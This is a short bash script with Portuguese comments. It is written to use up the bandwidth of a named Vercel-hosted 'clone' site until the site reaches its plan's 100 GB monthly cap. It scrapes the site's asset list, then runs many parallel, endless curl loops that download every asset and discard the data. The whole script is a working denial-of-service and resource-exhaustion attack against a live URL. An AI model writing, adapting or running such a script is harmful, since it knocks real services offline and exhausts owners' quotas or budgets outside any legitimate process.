#!/usr/bin/env bash
# Consome banda do clone até o teto do plano Hobby da Vercel (100 GB/mês).
# 23 assets + HTML ≈ 2 MB por passada. 100 GB ≈ 50 mil passadas.
# Uso: ./banda.sh [paralelo]   (padrão 12)

C=https://projetosdrywall.vercel.app
P=${1:-12}
mkdir -p /tmp/clone
cd /tmp/clone || exit 1

curl -s "$C/" -o index.html
grep -oE 'Assets/[^"]+' index.html | sort -u > lista.txt
echo "assets: $(wc -l < lista.txt)"

baixa() {
  while read -r a; do curl -s "$C/$a" -o /dev/null; done < lista.txt
  curl -s "$C/" -o /dev/null
}
export -f baixa

passada() {
  while true; do baixa; echo -n "."; done
}
export -f passada
export C

echo "rodando $P paralelos — ctrl+c para"
for _ in $(seq "$P"); do passada & done
wait
